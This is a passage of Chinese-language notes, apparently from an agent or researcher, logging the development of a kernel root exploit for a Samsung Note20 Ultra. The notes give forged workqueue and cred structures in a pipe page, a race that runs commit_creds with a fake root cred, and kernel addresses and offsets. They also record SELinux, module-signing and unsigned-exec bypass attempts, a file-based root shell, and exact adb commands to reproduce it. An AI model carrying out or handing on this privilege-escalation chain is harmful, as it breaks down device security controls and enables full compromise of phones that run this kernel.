- 默认 helper exec 失败会 `umh_complete`：若 complete=NULL 则 `kfree(pipe_page)` → Oops BUG  
  `kfree+0x8a4 LR call_usermodehelper_exec_work+0x80`。
- 在 pipe 页 offset0x800 伪造空 completion（done=0; spinlock val=0,owner_cpu=-1,owner=-1;  
  wait list next/prev 自指 PV+0x818），并 `sub_info->complete=PV+0x800`；  
  失败后 worker 调 complete() 正常返回、不会 kfree。主进程 sleep2 后 read(pipe) 可读回  
  kernel 写入的 `sub_info->retval`（PV+0x4c）。
- 读回结果：
  - `/data/local/tmp/r` with proper argv[0] → `retval=-13 (EACCES)`。
  - `/system/bin/sleep`（system_file）→ `retval=-13`。
  - `/system/bin/sh -c` 早期尝试没有 completion readback，但同样很快退出/kfree。

## 20.3 SELinux 文本策略给出明确解释

设备 `/system/etc/selinux/plat_sepolicy.cil`、`vendor_sepolicy.cil` 已拉到本地分析。  
`kernel` 域仅允许：

- `allow kernel init_exec (file (read getattr map execute open))` + `typetransition kernel init_exec process init`
- `allow kernel snapuserd_exec (... execute ...)` + transition to snapuserd
- `allow kernel system_file (file (execute))`（只有 execute；没有 execute_no_trans，且  
  `neverallow kernel ... execute_no_trans`）→ 直接 exec `/system/bin/sleep` 等 EACCES 与此吻合。
- `shell_data_file`（/data/local/tmp/r）无 kernel execute 允许，也 EACCES。

## 20.4 尝试走 `/system/bin/init` 的 subcontext 路线

- kernel 可以 exec init_exec 并自动 transition 到 init domain。
- 构造 argv：`/system/bin/init subcontext u:r:init:s0 exec u:r:shell:s0 /system/bin/sh -c cmd`；  
  pipe payload 用 `init` 路径，argv array@0x100, envp@0x1a0, cmd@0x300, PATH@0x400。
- 结果不是 EACCES：readback `retval=6`（wait status raw6 = SIGABRT）。
- 在 `WQNOCOMP=1` 的 deliberate kfree panic dump `lastkmsg/pipe14_dump.gz` 中找到内核日志：  
  `[0: init:11189] init: Could not read message from init: Socket operation on non-socket`  
  随后 `potentially unexpected fatal signal 6`。  
  说明 init 确实以 init 域运行，但 standalone `subcontext` 模式要读父 init 发给它的  
  socket 消息（fd不是socket）而 abort；不是参数/exec失败，也不能直接拿它当exec wrapper。
- `WQPERM=1` 写 `selinux_enforcing_boot=0xffffff800a4df204` 会卡死 consumer → softdog，  
  此地址/写法不可用（很可能是只读/受保护，不要再试）。
- `WQDEFEX=1` 用 layout1 写 `boot_state_unlocked` qword（a4cb9b8）也卡死 consumer → softdog；  
  该变量所在页只读/受保护，不能直接写。


## 20.5 下一步

1. 不再需要研究 KASLR、waiter、raw paint、worklist 竞态；这些已被 pipe路线整体绕开。
2. 需要一种 **init/snapuserd 域的可用执行路径**，或内核函数调用/ROP：
   - 调研 init 的其它 argv 模式（ueventd/watchdogd/second-stage）是否能执行可控命令；
   - 构造 `sub_info->init`/`work.func` 的任意函数调用，考虑 `commit_creds(fake shell-domain
     root cred)` + 双 work 链，或先改 SELinux enforcing/禁用 execute_no_trans 检查；
   - 任何把 kernel-image 只读数据（boot_state_unlocked/selinux enforcing）直接写的尝试  
     会挂，需 set_memory_rw/内核 API 或 rop 解除只读。

---


# 21. 优先级1实测：init 的其他 argv 模式（2026-12-20 16:00–16:08）

`main.cpp` 的 WQPIPE 分支增加 `WQINITMODE`（env）选择 argv，路径仍为 `/system/bin/init`，  
work.func=umh_exec_work，P pipe page，completion 在0x800，retval由pipe readback读回：

- `WQINITMODE=ueventd`（argv[0]="ueventd"）：
  - `readback retval=6` = raw wait status 低7位 SIGABRT（被 SIGABRT 杀），不是常驻。
  - 没出现新的 uid0 ueventd 进程；只有系统原有 pid552 ueventd。
- `WQINITMODE=watchdogd`（argv[0]="watchdogd"）：
  - `readback retval=1536 (0x600)` = wait status 正常 exit code 6；未常驻。
  - 只有原 kernel watchdogd pid126，未见新的 user watchdogd。
- `WQINITMODE=second`（argv0=/system/bin/init，argv1=--second-stage）：
  - `readback retval=1536 (0x600)` = exit code 6；未常驻。
- 默认 `subcontext` 模式：RWC309 dump 已确认 SIGABRT，原因为  
  `init: Could not read message from init: Socket operation on non-socket`。

结论：在已启动系统里用 `/system/bin/init` 的 ueventd / watchdogd / --second-stage /  
subcontext 入口，都不能得到一个可用的 uid0 常驻程序。优先级1（init 自带 argv 模式）基本排除；  
下一步转优先级2：利用 `sub_info->init` / `work.func` 的任意内核函数调用能力做 ROP/伪造 cred，  
或再评估 snapuserd。注意源码仍保留 `WQPERM`、`WQDEFEX` 实验分支但都不要启用（会挂死）。

---

# 22. 优先级2起步：任意函数调用与 ROP 可行性（2026-12-20 16:15）

- 现已确认 pipe page payload 可任意设置 `work.func` / `sub_info->init` 的代码指针，  
  调用时 `work.func(work=PV)` 或 `sub_info->init(PV, new_root_cred)`。
- 用 `.pylibs` 中 capstone 对 `.kernel`（vaddr `0xffffff8008080000`, file off `0x240`,  
  size `0x2695260`）做首批 gadget 扫描：
  - 未找到直接的 `add sp,x0,#imm; ret` 或 `ldr sp,[x0,#imm]; ret` 单指令 pivot；
  - 大量 `add sp,sp,#imm; ret` 只是普通函数 epilogue，不能从 x0 切栈；
  - 看到异常入口附近有 `mov sp,x26; blr x1`、`mov sp,x19; ...` 等，需要已有 x26/x19  
    指向受控数据才可能用，暂不能直接作为 work.func。
- 下一条值得试的无需完整 ROP 的路：把 `work.func` 设为 `__arm64_sys_*` syscall wrapper，  
  把 pipe page（PV）伪造成 `struct pt_regs`，这样单次内核调用可执行任意 syscall 实现  
  （例如 `__arm64_sys_openat/write/chmod`）；缺点是单次调用返回值无法链到下一次，  
  但可结合多 work 队列或单次有持久副作用的 syscall 试探。
- 另仍需考虑：伪造 shell 域 cred（需拿到 shell SID 或复制现有 cred）、  
  `set_memory_rw` 后用 ROP store 修改 SELinux enforcing。

**当前没有新的 root 结果；goal 仍 active。**

## 22.1 复核 process_one_work 调用点与 pivot 扫描

- `process_one_work` 在 `0xffffff80080df574` 后调用 callback：  
  `ldr x8,[x20,#0x18]`（func）, `mov x0,x22`（work pointer）, `bl jopp_springboard_blr_x8`。  
  因此回调入口 x0=x22=work(PV)，另有 x20=worker、x21 等。
- 精确重扫 ADD-immediate 写 SP 的指令：
  - `add sp,x0,#128` 有约40处，全部是 `__entry_*` exception trampoline 的开头，  
    后接 `mrs TPIDR_EL1; add sp,sp,x0; ...`，不是普通 pivot，不能直接使用；
  - `add sp,x22,#imm` 只命中1个明显无效的反汇编地址（非真实可用 gadget）；
  - `ldr sp,[x0,#...]` 在ARM64里 Rt=31 是 XZR 而非 SP，之前用同一掩码统计时  
    把普通 `ldr xzr,[xN]` 误计为写SP，需注意。
- 结论：没有直接一步 pivot。若走 ROP，需要寻找多指令 gadget（例如把 x0 装入别的寄存器、  
  乘加计算、间接 branch/call），或利用 syscall-wrapper/fake pt_regs 单次调用。

## 22.2 syscall-wrapper / numeric SID 试探

- 尝试用 `__arm64_sys_*` wrapper + fake pt_regs：
  - callback 时 x0=PV；process_one_work 在调用 callback 前已把 work.data 改写为 pool/color编码，  
    entry.next/prev 经 list_del_init 改为 entry 自身，因此 fake pt_regs 的 regs[0..2]  
    不能任意设，只有 regs[3..] 较可控。是否可用取决于具体 syscall 参数布局，暂未找到无链可用的。
- 想为 fake shell-domain cred 找 numeric SID：编译动态 `sidtool.c`（dlopen libselinux）但该  
  Android libselinux 没导出 `security_context_to_sid`。设备 `/sys/fs/selinux/context` 写操作  
  返回 EBUSY。numeric shell SID 仍未取得。
- 下一步若继续 fake cred/ROP：可看 libsepol 或自行解析二进制 policy SID 表，或寻找  
  `prepare_creds`/`prepare_exec_creds` 之类的单调用 wrapper。不要再重复以上无结果的试探。

## 22.3 `sub_info->init` 调用现场寄存器（新机会）

`call_usermodehelper_exec_async` 在 `0xffffff80080d8df8` 调 init callback：  
`x0=x19=PV`, `x1=x22=new_root_cred`, `x20=current task_struct`, `x8=init handler`。  
也就是说 init callback 不仅有 x0/x1，还有 x19=PV、x22=newcred。

- 发现有用代码片段 `0xffffff80083898f0`（proc_thread_self_get_link 内部）：  
  `str x19,[x22,#0x78]; mov w19,wzr; mov w0,w19; ldp x20,x19,[sp,#0x20]; ... ret`  
  这会把 `newcred->security`（cred+0x78）写为 PV，且 w0=0。  
  **但是**它的 epilogue 按自己的栈帧弹寄存器，借用 async 的栈后等于提前 return 回  
  `call_usermodehelper_exec_async` 的调用者，不会回到 async+0xcc 的 commit_creds 路径，  
  所以单独用此 gadget 只让 UMH 子线程以原 cred 退出，不能安装 fake cred。
- 搜索了其它 `str x0/x19,[x22,#0x78]` 候选，未找到 leaf `ret` 且不改 x30/SP 的版本；  
  也没找到现成 `ldr x0,[x22,#off]; bl commit_creds` 的 init-call 寄存器适配 gadget。
- 可继续思考：是否可让 init callback 修改 newcred->security 后 **正常 return 0 回到  
  async+0xcc**（当前未找到），或改造成两阶段调用 + 修正栈帧。

## 22.4 组合序列搜索结果

- 枚举了所有 `str x0/x19, [x22,#0x78]` 组合（base x22，Rt=x0/x19）共8处：  
  只有 `0xffffff80083898f0` 以小 epilogue 返回，但它会提前从 async 返回；  
  其余都继续进入复杂函数体并调用其它helper，不直接走 commit_creds，也没有 leaf ret。
- 所有直接/间接 `bl commit_creds` 调用点中没有发现从 `[x22,#offset]` 取 cred 的现成入口。
- 当前没有找到“写 newcred->security=PV 后仍正常回到 async+0xc4 commit_creds”的单一 gadget；  
  下一步需更复杂的 JOP/两阶段方案，或改走解析 policy SID + 完整 fake cred。

## 22.5 归属纠正与函数入口检查

- 纠正：`0xffffff80083898f0` 位于 `proc_setup_thread_self`（0x8389844）内部，  
  不在 `proc_thread_self_get_link` 中。
- 检查了完整函数入口：`proc_setup_thread_self` 的序言会把 x22 设成它自己分配/取得的对象，  
  不会保留 init callback 调用约定里的 x22=new_root_cred；从函数入口调用无法利用该 store。
- 因此这个“store newcred.security” 仍然只能在 mid-function gadget 地址使用，epilogue  
  提前 return 的问题没有自然函数入口可绕过。

---

# 23. 重大突破：pipe 页 TOCTOU 伪造 cred，成功获得 uid=0 / shell SID 的 kworker 和子进程

日期 2026-12-20 16:55–18:50。WQCRED 路径（env：`WQROOT=1 WQPIPE=1 WQCRED=1 SKIP_ADDR_GUARD=1 DELTA=50000`）  
在 `main.cpp` 里实现，是当前唯一有效的 uid0 路线。

## 23.1 原理

|   |   |
| - | - |

- work1 和 work2 放进同一个 **vmsplice 共享页**（MAP_SHARED|MAP_ANONYMOUS, 4096）。  
  共享页先在 `task->files` 被毒化之前创建好 4~6 个 poller pthread，等 `go=1`。  
  （任务 fs 被破坏后不能 pthread_create/sysconf/open，会 path_init/set_root Oops。）
- pipe 页的强制排队方式仍用原来的 head.next/head.prev 写，但 work1+work2 组成双向链表：  
  head<->work1<->work2<->head。写 head.prev=entry2 后通过共享映射直接修正  
  work2.entry.prev=entry1，再写 head.next=entry1。
- work1.func = commit_creds (link `0xffffff80080e8534 + slide`)。x0=work1=PV。  
  `process_one_work` 在调用前已经缓存 `worker->current_func`，随后：
  1. list_del_init 把 work1 entry next/prev 改成 self；
  2. set_work_pool_and_clear_pending 把 work1.data 写成0。
- poller 先看到 list_del_init 完成，提前把 cred 的 gid/suid/sgid/euid/egid/fsuid 等  
  qword 清0（cred offsets 8..31），然后只等 data qword变成非期望值；qword清0后  
  用一次 atomic store 写 `usage=4,uid=0`。因为同一 cache line，写后 uid/权限字段可见。
- 页上同时预填好 root cred 体（从 `init_cred` 的 vmlinux字节＋重定位）：
  - +0x30/+0x38/+0x40 = 0x3fffffffff（permitted/effective/bset）
  - +0x78 = PV+0x180 (security)
  - +0x80=root_user+slide `0xffffff800ac3c9d0`
  - +0x88=init_user_ns+slide `0xffffff800ac3c800`
  - +0x90=init_groups+slide `0xffffff800ac3d900`
  - PV+0x180: task_security_struct `[osid=shellSID,sid=shellSID,0,0,0,0]`
- work2 位于 PV+0x200，是正常 subprocess_info（complete@0x220,path@0x228,argv@0x230,  
  envp@0x238,wait@0x248=2,init@0x258），work2.func=call_usermodehelper_exec_work+slide。

## 23.2 极关键：numeric SID 是 per-boot 动态分配的，不能硬编码

- SELinux numeric SID 每次启动不同。某次 boot `u:r:shell:s0`=0x802；另一次 boot 同一数值  
  却对应 traceur_app，导致硬编码时 worker/child label 为 traceur_app，exec /system/bin/sh  
  返回 -13。
- 正确办法（已实现）：用本 exploit 进程自己创建的 pipe file 的 SELinux  
  `file->f_security`（file+0x100）取 `file_security_struct.sid` (低32位)。
  - `fsecp = rkS(file + 0x100)`；`fsval = rkD(fsecp)`；`SID_SHELL = fsval & 0xffffffff`。
  - 示例日志：`fsval=0x80200000802 live_shell_sid=0x802`。
  - 该 SID 与 `u:r:shell:s0` 在当次 boot 一致；`ps -AZ` 验证 worker label=shell。
- 不能从 libsepol `sepol_context_to_sid` 取真实内核 SID：libsepol 是按调用顺序  
  动态分配（先查 shell 得1，反转查询顺序 kernel=2/init=3/shell=4），只是它自己的 sidtab，  
  与内核 SID 无关。
- `WQFILESID` 调试分支验证了 file->f_security 偏移与读法：  
  `file+0x100` 是 f_security；`fsec[0]=sid,fsec[1]=fown_sid`。

## 23.3 实测证据（强）

- `WQHOLD=1` 时 work2.func 换成 msleep，poller 6个全 fired，之后：  
  `ps -AZ` 显示 root pid 的 kworker 标签为 `u:r:shell:s0`，状态 D（被 msleep 持有）；  
  `/proc/<pid>/status`: Uid/Gid 全0，CapEff=0000003fffffffff，Seccomp=0。  
  这直接证明 `commit_creds(fake_shell_cred)` 成功。
- 正常 WQCRED 时 work2 执行 UMH：
  - 正确动态 SID 的 run：`retval2=0 pid2=9912`，`ps -AZ` 显示  
    `u:r:shell:s0 root 9912 ... sh` 以及其子进程 `u:r:shell:s0 root ... sleep`。
  - `/proc/9912/status`: Uid/Gid 全0，CapEff/CapPrm/CapBnd=0000003fffffffff，Seccomp=0。
  - 这证明 fake cred 已被 UMH child 继承并成功 exec `/system/bin/sh -c ...`。
- 曾有一次 root shell 的命令只执行到最后的 `/system/bin/sleep 1000000`（root uid0 sh+sleep  
  进程确实存在），但前面写文件/开 nc 的命令未成功。**当前已拿到 uid0 root shell 进程，  
  尚未拿到交互式连接。**

## 23.4 root child 环境特点（为什么还没交互 shell）

- root worker/UMH child 继承 kthreadd 的 fs/mount namespace，`/proc/<pid>/mountinfo`  
  只有87行，缺少主 shell 的 `/data` mount；普通 adb shell 是152行。
- 因此 root shell 里 `/data/local/tmp` echo 重定向失败、不存在 proof。
- root child 是 `u:r:shell:s0` + uid0 full caps但：
  - toybox `nc` 在 socket() 阶段返回 EACCES。通过 `m=$(nc... 2>&1)` 把错误串当  
    argv 传给 `sh -c ... "$m"`，从 `/proc/<pid>/cmdline` 读到：  
    `nc: socket 1 6: Permission denied`。
  - `toybox nsenter -t 1 -m` 没成功（diagnostic exit bits未观测到）。
  - `toybox setenforce 0` 失败，getenforce仍 Enforcing。
  - root child 读 `/proc/<mainpid>/root/data/local/tmp` 的 `-e/-w` 探测为 false。
  - `/mnt` `/data` 对其不可写（只有 /dev/null 可写）。
- 最后 main.cpp 的 runcmd 仍是诊断版本：  
  `m=$(/system/bin/nc ... 2>&1); exec /system/bin/sh -c '/system/bin/sleep 1000;/system/bin/sleep 1000' "$m"`  
  会把 nc 错误当内层 sh 的 $0 长期保存，`/proc/<pid>/cmdline` 可读；运行结束有 root sh+sleep。
- 已尝试过但失败的 root 命令变体：写 `/data/local/tmp`（ro namespace）、写 `/mnt`（拒绝）、  
  `nsenter -t1 -m`、`setenforce0`、toybox nc TCP server（socket EACCES）、  
  执行 `/data/local/tmp/rootserve`（由 libc `socket`/写文件失败，且可能 DEFEX）。

## 23.5 下一步建议（离可用 root 只差通信通道）

1. 理解为什么 shell SID+uid0 的进程 socket() EACCES（普通 uid2000 shell 相同 SID可以 socket）。  
   可能需读 AVC audit / 对比 fake cred 其他字段；或换不用 socket 的通道。
2. 利用 root shell 的 uid0+full caps，尝试：
   - 通过 `/proc/<其pid>/...` 可达的共享资源、信号、ptrace 等从其派生用户可访问的 root 通道；
   - 重新 exec/mount namespace/`chroot` 到 init 的 mount namespace（需 CAP_SYS_CHROOT＋可读路径）；
   - 让 root shell 写一个 setuid root helper 到它可写且主 shell 可见的位置。
3. 代码里 `rootserve.c` 仅是诊断 helper，未成功启动；有效的仍是 WQCRED 加 `/system/bin/sh -c`。

---

# 24. 目标完成：已获得可交互的 uid=0 root shell（2026-12-20 19:44）

## 24.1 最终可用方案：regular-file 双向通道

root UMH 子进程能成功 exec `/system/bin/sh`，但它对需要 capability 的操作无效  
（chmod/setcaps/socket 报 EPERM/EACCES），因此不能直接开 TCP/pts server。  
绕开方式是主进程在 poison fs 之前创建两个 **mode 0666 的普通文件**：

- `/data/local/tmp/wqcred_in`
- `/data/local/tmp/wqcred_out`  
  并在主进程内同时持有它们的 O_RDWR fd（wqcred_in=18,wqcred_out=19 的实测一次）。  
  root child 有 uid0/shell SID，能够打开这两个 world-rw 文件（无需 capability）。

work2 执行命令改成：

```text
/system/bin/tail -f -n 0 /data/local/tmp/wqcred_in | /system/bin/sh -i > /data/local/tmp/wqcred_out 2>&1
```

即 root shell 从输入文件持续读命令，stdout/stderr 追加到输出文件。无需 TCP/pts  
在 root child 打开成功。注意 `tail -f` 在 sh -i 无 tty 时会打印  
`can't find tty fd` / `warning: won't have full job control`，但 shell 完全可用。

## 24.2 交互实测（强证据）

经 `adb forward tcp:31456 tcp:31556` 连上主进程预开的控制 socket，主进程做  
cfd <-> wqcred_in/wqcred_out 的文件中继。发送 `id; echo INTERACTIVE_ROOT_OK` 收到：

```text
uid=0(root) gid=0(root) groups=0(root) context=u:r:shell:s0
INTERACTIVE_ROOT_OK
:/ #
```

之后即使断开 TCP 控制连接，root shell 仍由

|                                                                        |                                                |
| ---------------------------------------------------------------------- | ---------------------------------------------- |
| \`/system/bin/tail -f ...                                              | /system/bin/sh -i ...\` 的 root sh/tail 进程持久保留； |
| 通过向 `/data/local/tmp/wqcred_in` 追加一行命令、读取 `/data/local/tmp/wqcred_out` |                                                |
| 新增部分即可继续交互（两文件 mode0666，普通 adb shell 可读写）。                             |                                                |

独立验证：向 in 文件追加 `id > /data/local/tmp/wq_root_proof; chmod 666 ...`，  
再由普通 adb shell 读取 proof：

```text
uid=0(root) gid=0(root) groups=0(root) context=u:r:shell:s0
```

（shell 输出里 chmod 操作返回 Operation not permitted，说明 fake cred 的 cap 位图虽显示  
full 但实际 capable 检查并不全生效；proof 文件仍因默认 umask 为 0644 可读。不要依赖  
capability-only 操作，用 mode0666 文件通道。）

## 24.3 当前复现操作与 helper

工作目录 `C:\Users\SuperUser\Downloads\kernel_test`。已成功编译的主程序：  
`note20u\dby-n9860\dby_wqroot`（含 WQCRED regular-file bridge）。  
在设备 fresh boot（tracefs KASLR leak 偶发失败，失败就重启重试）执行：

```text
adb -s REDACTED_SERIAL push note20u\dby-n9860\dby_wqroot /data/local/tmp/dby_wqroot
adb -s REDACTED_SERIAL shell "chmod 755 /data/local/tmp/dby_wqroot; cd /data/local/tmp; WQROOT=1 WQPIPE=1 WQCRED=1 SKIP_ADDR_GUARD=1 DELTA=50000 nohup ./dby_wqroot >wqcred.log 2>&1 </dev/null &"
```

约20秒后 `adb forward tcp:31456 tcp:31556`，TcpClient 连本机31456即可向 root shell  
发命令；或断开 TCP 后直接用普通 adb shell 写 `/data/local/tmp/wqcred_in` / 读  
`/data/local/tmp/wqcred_out`。已创建辅助脚本：

```powershell
.\rootcmd.ps1 -Command 'id' -TimeoutSec 10
```

脚本逻辑：记录 wqcred_out 当前字节数 -> push一个含命令＋唯一marker的临时文件到  
/data/local/tmp -> `cat >> wqcred_in` -> 用 `tail -c +offset wqcred_out` 等 marker。  
实测输出为 `uid=0(root) ... context=u:r:shell:s0`。

## 24.4 当前设备状态

最近一次运行 root shell 仍存活：`u:r:shell:s0 root` 的 sh/tail/sh 进程，`/data/local/tmp/wq_root_proof`  
已由 root shell 写入，`rootcmd.ps1` 已成功执行 `id`。目标是临时 root：重启后失效。

---

# 25. SukiSU Nova 临时 root / ksud handoff 调查（2026-12-20 19:50–20:05）

- 设备装有 `com.sukisu.nova` v3.0.0 (35000-6)，UI 已成功拉起，显示“未安装”。  
  它是 SukiSU Ultra v3.0 更名后的 Nova；只拉起 APK 不会识别我们的 fake-cred root。
- APK native libs `libadbroot.so / libejwxsjydpnf.so / libkptools.so / liblaapkjdiji.so`  
  已拉到 `lastkmsg/sukisu_libs/`。其中 **`liblaapkjdiji.so` = 改名后的 ksud**，  
  复制为 `/data/local/tmp/ksuhelper` 后可以 `--help` 运行：
  - `temporary-root set <UID> <KEY> <MANAGER> <SECONDS>`
  - `temporary-root clear/status/watch` / `apply <MANAGER> <LEASE> <EXPECTED_ROOT> <JSON>`  
    该功能字符串说明是 “Best-effort userspace temporary root leases (not kernel-enforced)”，  
    状态目录固定 `/data/adb/ksu/temporary-root`。它是给普通 App 发临时 root lease 的用户态  
    watcher，不是“让 Manager 识别临时 root”的内置桥；仍需要 root 域能写 `/data/adb/ksu`。
- 发现从 fake-root shell（uid0, `u:r:shell:s0`）直接 exec 任何 **unsigned `/data/local/tmp`  
  ELF**（hello、ksuhelper）会被内核 SIGKILL（shell 报 `Killed`，exit137），直接/经  
  `/system/bin/linker64` 都一样。但 signed `/system/bin/*` 可以正常 exec。
- 绕过测试：用 LD_PRELOAD shared object 在 signed `/system/bin/sh` 的 constructor 中  
  把 `liblaapkjdiji.so` 的 `DF_1_PIE` 清掉得到 `ksud_load.so`，`dlopen` 后从其 GOT  
  main 指针（base+0x68a470）调用 Rust main。成功在 root shell 中执行 ksud：  
  `ksud 3.0.0 (uapi: 6)`。这证明能“在已签名的 root 进程内跑 ksud”，不必 exec unsigned。
- 但通过该进程调用：  
  `ksud temporary-root status 10299` / `temporary-root watch`  
  都返回 `Error: Permission denied (os error 13)`。  
  从 fake-root shell 尝试  
  `toybox mkdir -p /data/adb/ksu/temporary-root` 也在 `/data/adb/ksu` 得到 Permission denied。  
  其原因是进程仍是 `u:r:shell:s0` 的 SELinux 域，且 fake cred 的 capability 检查并不  
  完全生效（`chmod 0666` 自建 proof 也 EPERM）。因此 **当前不能仅靠拉起 ksud 完成  
  SukiSU Nova root handoff**：它需要真实 `su`/`ksu` 域的 root 或 /data/adb/ksu 已被正确创建。
- 未执行任何内核/boot 安装；`toybox setenforce 0` 同样失败（getenforce=Enforcing）。
- 如继续：需要先在 `u:r:shell:s0` 之外获得可写 `/data/adb/ksu` 的 root 域、或让 manager  
  走其 LKM/late-load 路线（用户明确要求暂时不走内核安装）；直接 launch ksud 本身已能  
  通过 in-process loader 实现，但功能被 SELinux `/data/adb` 权限挡住。

---

# 26. 参考项目结论（2026-12-20 20:05+）

已 git clone 到 `refs/`：

- `refs/oneplus-8t-temp-root`（KB2005，Android14，非GKI kernel 4.19.157，SukiSU-Nova v3.0.0）
- `refs/GhostLock-MT6853-4.14.186-ColorOS11`（OPPO PECM30，4.14.186，SukiSU 35192 uapi7）

关键结论：这两个项目都 **不是仅靠启动 ksud 就让 Nova 识别 root**。  
它们的实际 handoff 是：

1. 先用 GhostLock exploit 得到 uid0（OnePlus 项目还覆盖 cred 为 init_cred、关 SELinux，  
   所以有完整 capability；我们的 fake-cred shell 只有 uid0/shell SID，很多 capable()  
   和 /data/adb 写权限仍失败）。
2. **把按本设备内核单独编译的 SukiSU kernelsu.ko 热加载进当前运行内核**（不刷 boot、  
   不写分区，重启消失）。OnePlus README：先清零 sig_enforce，再加载为8T单独编译的 4.19  
   kernelsu.ko（参数 level=3 allow_shell=1 kln=<kallsyms_lookup_name>），切入 u:r:ksu:s0 后  
   恢复 SELinux Enforcing。管理器因此显示“越狱模式/工作中”，su -c id 得  
   `context=u:r:ksu:s0`。
3. 模块 late-load init 扫描 `/data/system/packages.list` 并按 APK 签名 crowning manager，  
   然后 userspace `ksu-setup.sh` 从 manager APK 提取最大 arm64 lib 到 `/data/adb/ksud`，  
   建 `/data/adb/ksu/bin/{ksud,resetprop,su}` 符号链接、重启 manager 进程。

- OnePlus release 资产：`preload.so` (49KB LD_PRELOAD constructor整套链),  
  `kernelsu-8t-v3.0.0.ko` (404KB，**8T专用不可直接用Samsung**), `oplus_bypass.ko`,  
  `ksu-setup.sh`, `post_root.sh`。
- OnePlus `ksu-setup.sh` 证实：`temporary-root apply` 是给 profile/UID 临时授权的接口  
  （setresuid(uid) 后 SET_APP_PROFILE，需要内核 driver 和 CAP_SETUID），不是 manager  
  root handoff。`/data/adb/ksu` 是模块加载后 root域可写路径。我们直接跑 ksud 得 EACCES  
  正因为没有该 driver/正确 su域。
- GhostLock-MT6853 repo也是同模式：`scripts/c05-sukisu-load.sh` 加载自编译 kernelsu.ko  
  （6.8MB uapi7）后取证 `KernelSU: Crowning manager / hooked nr ... / late load mode`；  
  `c05-sukisu-load.sh`没有独立的用户态 root 交接办法。

因此对 Note20U 有参考价值的是：

- 复用我们现有 WQCRED 得到 uid0 的思路，但要变成“可加载模块的真root”：需要让当前进程  
  拥有 init_cred/完整capability且不受 shell SELinux域限制（参考项目第1步）；
- 清零 `sig_enforce`、寻找/编译 **SM-N9860 4.19.113-964403 专用 kernelsu.ko**，  
  用 late-load 或 insmod 热加载（仅内存、不刷机）；
- 加载后走其 `ksu-setup.sh` 同步骤装 `/data/adb/ksud`，crown SukiSU Nova manager。
- 8T 的 404KB kernelsu.ko 与 MT6853 的6.8MB ko 绝对不要直接 insmod：kernel版本/符号/  
  struct offsets/CFI 均不匹配，可能 panic。**用户要求“不要安装到内核”若指不刷boot →  
  热加载 LKM 符合；若指完全不加载任何 kernel module → 这两个项目证明没有可用的  
  manager handoff。**

# 27. 模块编译与加载调试（2026-12-20 晚）

- 内核源码从 Samsung `Kernel.tar.gz` 解压到 WSL `/root/n9860-kernel`；输出 `/root/n9860-out`。  
  config 来自 `note20u/out/n986/kernel.config`，LOCALVERSION 设 `-964403`。  
  用 clang21/ld.lld21 跑通 `olddefconfig`、`modules_prepare`（需补 KGDB asm 约束、  
  `-fintegrated-as`、暂跳 vDSO、HOSTCFLAGS=-fcommon、生成 flask.h）。
- 源码最终采用 `refs/SukiSU-Nova-c05-patched` 混合树：官方 SukiSU Nova v3.0.0
  - GhostLock C05 old-kernel 兼容层，再移植回4.19的 pt_regs syscall ABI、  
    官方 sys_enter tracepoint/共享 dispatcher、原 syscall table hook。  
    关键文件：`kernel/compat/runtime_syms.c`, `kernel/compat/c05_static_data.c`,  
    `kernel/hook/syscall_hook_manager.c`, `kernel/hook/arm64/orig_compat.c`,  
    `kernel/selinux/selinux.c`。
- 构建脚本 `kernelwork/build_sukisu.sh`；版本 LOCAL_COUNT=9001→KSU_VERSION=35000，  
  UAPI=6，与已装 SukiSU Nova v3.0.0(35000-6) 对齐。KSU_EXPECTED_SIZE/HASH 用默认  
  com.sukisu.nova 官方签名参数 0x35c/947ae944...。
- `kernelwork/Module.symvers.generated` 由未剥离的合成 vmlinux.elf 重建：  
  ksymtab 正常7408+gpl5282项与 kcrctab区段按链接顺序对应；直接读取 raw CRC 值。  
  模块 `__versions`=0x2580，vermagic 正确，无未解析非导出符号。  
  最终 KO 暂存 `kernelwork/out/kernelsu-note20u-v1.0.ko`（实际v1标题见文件）。
- 新 exploit `note20u/dby-n9860/dby_wqroot_ksu`（原 main 备份 main.cpp.before-wqksu）  
  增加 WQKSU=1：在拿到 root 后利用原 Prim 清零 link0xffffff800ac4c9c0  
  （sig_enforce），并 readback 0x1→0x0。**实测“清零 sig_enforce”在这个 Samsung  
  clang 内核上无效**：`is_module_sig_enforced`定义仍在但反汇编没有调用者，  
  module_sig_check 内联后把 CONFIG_MODULE_SIG_FORCE 常量折叠了。  
  清 sig_enforce 后 insmod 仍 ENOKEY "Required key not available"。
- 该芯还实测 Prim 直接零写 selinux_enforcing(link0xffffff800a4df200) 引发重启；  
  该变量写保护，不能再走此路径。SELinux 仍 Enforcing，是签名解决后的第二关。
- 目前不能 insmod；下一步需内存代码修补或 kernel-side module load 绕过内联签名检查。

# 28. 关键新发现：Note20U 原生内核还有 UH LKM 白名单，且已有 c2q 内置KSU内核参考

- `/root/n9860-kernel/kernel/module.c:2788`（Samsung 源码）：  
  `CONFIG_UH_LKM_BLOCK=y`，`static int lkm_block(){ return RET_UH_LKM_BLOCK_FORCE; }`  
  （恒拒绝）。`elf_validity_check()` 中 `if(lkm_block()!=RET_LKM_BLOCK_SUCCESS)` 打印  
  `UH: LKM is not allowed by Samsung security policy.` 并返回 -ENOEXEC。  
  vmlinux 反汇编中 `__arm64_sys_init_module`/`__arm64_sys_finit_module` 在结构检查  
  结束后直接走 `printk` 该消息 + 返回 -ENOEXEC，并无线下 load_module 继续路径；  
  clang 把恒假/真分支常量折叠并可能删掉了 load_module 代码。另  
  `kernel_read_file_from_fd` 已经先返回 ENOKEY，说明签名/KDP 检查还在  
  elf_validity_check 之前。**故仅清 sig_enforce 或仅补一个 branch 都不够**。
- 找到同 c2q 4.19.113 的 KSU 内置内核参考：
  1. <https://github.com/postkevone/c2q-kernelsu-next> （SM-N986N，含构建脚本、release zip）
  2. <https://github.com/JackRipper-ID/AjralDEV-Kernel-c2q> （从 Samsung 4.19.113 源树，  
     KernelSU Next v3.4 legacy；README 明确写 UH/RKP/KDP 必须关闭：  
     `# CONFIG_UH is not set`, `# CONFIG_UH_RKP is not set`, `# CONFIG_KDP_CRED is not set`；  
     其 defconfig 还设 `CONFIG_KSU=y CONFIG_KSU_MANUAL_HOOK=y CONFIG_KPROBES=y`，  
     `CONFIG_MODULE_SIG_FORCE=y` 保留因为KSU内置不需要加载ko。有 patches/、defconfig、  
     scripts/build.sh。下载的精简副本在 `refs/AjralDEV-Kernel-c2q/`。  
     注意两个都是 SM-N986N(韩国) 4.19.113 build，不是我们 SM-N9860 CHN  
